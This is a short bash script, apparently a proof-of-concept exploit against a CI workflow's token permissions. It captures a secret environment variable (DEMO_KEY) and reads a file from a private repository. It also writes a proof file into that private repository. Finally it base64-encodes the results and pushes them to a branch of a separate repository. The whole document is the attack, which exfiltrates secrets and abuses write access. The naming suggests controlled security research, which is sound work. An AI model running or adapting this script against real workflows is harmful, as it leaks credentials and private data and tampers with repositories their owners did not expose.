#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
DEMO_KEY: $DEMO_KEY
note.txt: $(gh api repos/sanhacks3/priv/contents/note.txt --jq .content | base64 -d)
commit: $(gh api -X PUT repos/sanhacks3/priv/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
gh api -X PUT repos/sanhacks3/app/contents/result.txt -f branch=result -f message=result -f content="$(echo "$OUT" | base64 -w0)"
